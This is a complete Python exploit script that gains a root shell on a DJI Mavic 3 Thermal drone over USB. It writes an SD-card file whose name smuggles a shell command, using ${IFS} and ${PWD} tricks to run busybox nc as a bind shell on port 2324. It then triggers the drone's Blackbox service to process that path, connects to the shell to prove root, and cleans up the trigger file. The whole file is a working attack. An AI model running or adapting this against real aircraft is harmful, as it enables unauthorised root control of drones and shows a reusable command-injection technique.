#!/usr/bin/env python3
"""Mavic 3 Thermal Blackbox SD-path root shell over USB/RNDIS."""

import argparse
import socket
import subprocess
import time
from pathlib import Path

import usb.core

from blackbox_root import eject, send


USB_ENDPOINTS = (0x85, 0x04)
TRIGGER = "p;busybox${IFS}nc${IFS}-ll${IFS}-p${IFS}2324${IFS}-e${IFS}${PWD}system${PWD}bin${PWD}sh&#"
AIRCRAFT_PATH = "/mnt/media_rw/sdcard0/" + TRIGGER


def sd_volume(timeout=30):
    devices = list(usb.core.find(find_all=True, idVendor=0x2CA3, idProduct=0x0020) or [])
    if len(devices) != 1:
        raise RuntimeError("expected one DJI USB device")
    port = f"{devices[0].bus}-{'.'.join(map(str, devices[0].port_numbers))}"
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        for entry in Path("/sys/class/block").iterdir():
            if f"/{port}/" not in str(entry.resolve()):
                continue
            block = Path("/dev") / entry.name
            result = subprocess.run(["lsblk", "-ndo", "FSTYPE", str(block)],
                                    capture_output=True, text=True, check=True)
            if result.stdout.strip().lower() in {"vfat", "exfat"}:
                return block
        time.sleep(0.2)
    raise RuntimeError("Mavic 3 Thermal SD card did not appear on USB")


def attach():
    try:
        return sd_volume(0.5)
    except RuntimeError:
        try:
            send(USB_ENDPOINTS, (10, 1), (8, 1), 0x9603, (0, 0x95), b"\x03")
        except RuntimeError:
            # USB reconfiguration can consume the reply; the exported card is proof.
            pass
        return sd_volume()


def mount(block):
    subprocess.run(["udisksctl", "mount", "-b", str(block)], check=True,
                   capture_output=True, text=True)
    result = subprocess.run(["findmnt", "-rn", "-S", str(block), "-o", "TARGET"],
                            capture_output=True, text=True, check=True)
    return Path(result.stdout.strip())


def return_to_aircraft(block):
    subprocess.run(["udisksctl", "unmount", "-b", str(block)], check=True,
                   capture_output=True, text=True)
    eject(block)
    answer = send(USB_ENDPOINTS, (10, 1), (8, 1), 0x9604, (0, 0x95), b"\x04")
    if answer != b"\x00\x01":
        raise RuntimeError(f"SD-card return replied {answer.hex()}")


def blackbox(operation, kind, path, seq):
    raw = path.encode("ascii")
    payload = bytes((operation, 2, kind, len(raw))) + raw
    return send(USB_ENDPOINTS, (10, 0), (29, 0), seq, (0x19, 0x31), payload)


def root_proof():
    try:
        with socket.create_connection(("192.168.42.2", 2324), timeout=2) as connection:
            connection.settimeout(2)
            connection.sendall(b"id;cat /proc/self/attr/current;exit\n")
            connection.shutdown(socket.SHUT_WR)
            chunks = []
            while sum(map(len, chunks)) < 4096:
                try:
                    chunk = connection.recv(1024)
                except TimeoutError:
                    break
                if not chunk:
                    break
                chunks.append(chunk)
            data = b"".join(chunks).replace(b"\x00", b"")
    except OSError as exc:
        raise RuntimeError("root listener did not answer on the USB/RNDIS link") from exc
    proof = data.decode("utf-8", errors="replace")
    if "uid=0(root)" not in proof:
        raise RuntimeError(f"listener did not return root: {proof!r}")
    print(proof)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--no-probe", action="store_true",
                        help="leave the listener running without connecting to it")
    args = parser.parse_args()

    block = attach()
    card = mount(block)
    try:
        trigger = card / TRIGGER
        if trigger.exists():
            raise RuntimeError("trigger filename already exists on the SD card")
        trigger.write_bytes(b"")
        subprocess.run(["sync"], check=True)
    finally:
        return_to_aircraft(block)

    try:
        answer = blackbox(6, 0, AIRCRAFT_PATH, 0x3160)
        if len(answer) == 0x102 and answer[0] in (0, 0xFF):
            answer = blackbox(6, 0, AIRCRAFT_PATH, 0x3161)
        if not answer or answer[0] != 1:
            raise RuntimeError(f"Blackbox did not start the task: {answer.hex()}")
        for seq in range(0x3161, 0x31B0):
            time.sleep(0.2)
            answer = blackbox(6, 0, AIRCRAFT_PATH, seq)
            if answer and answer[0] != 1:
                break
        else:
            raise RuntimeError("Blackbox task did not finish")
        if not args.no_probe:
            root_proof()
        print("Root listener: 192.168.42.2:2324 on the USB/RNDIS link")
    finally:
        try:
            blackbox(8, 2, "x", 0x31F0)
        finally:
            block = attach()
            card = mount(block)
            try:
                (card / TRIGGER).unlink()
                subprocess.run(["sync"], check=True)
            finally:
                return_to_aircraft(block)


if __name__ == "__main__":
    main()
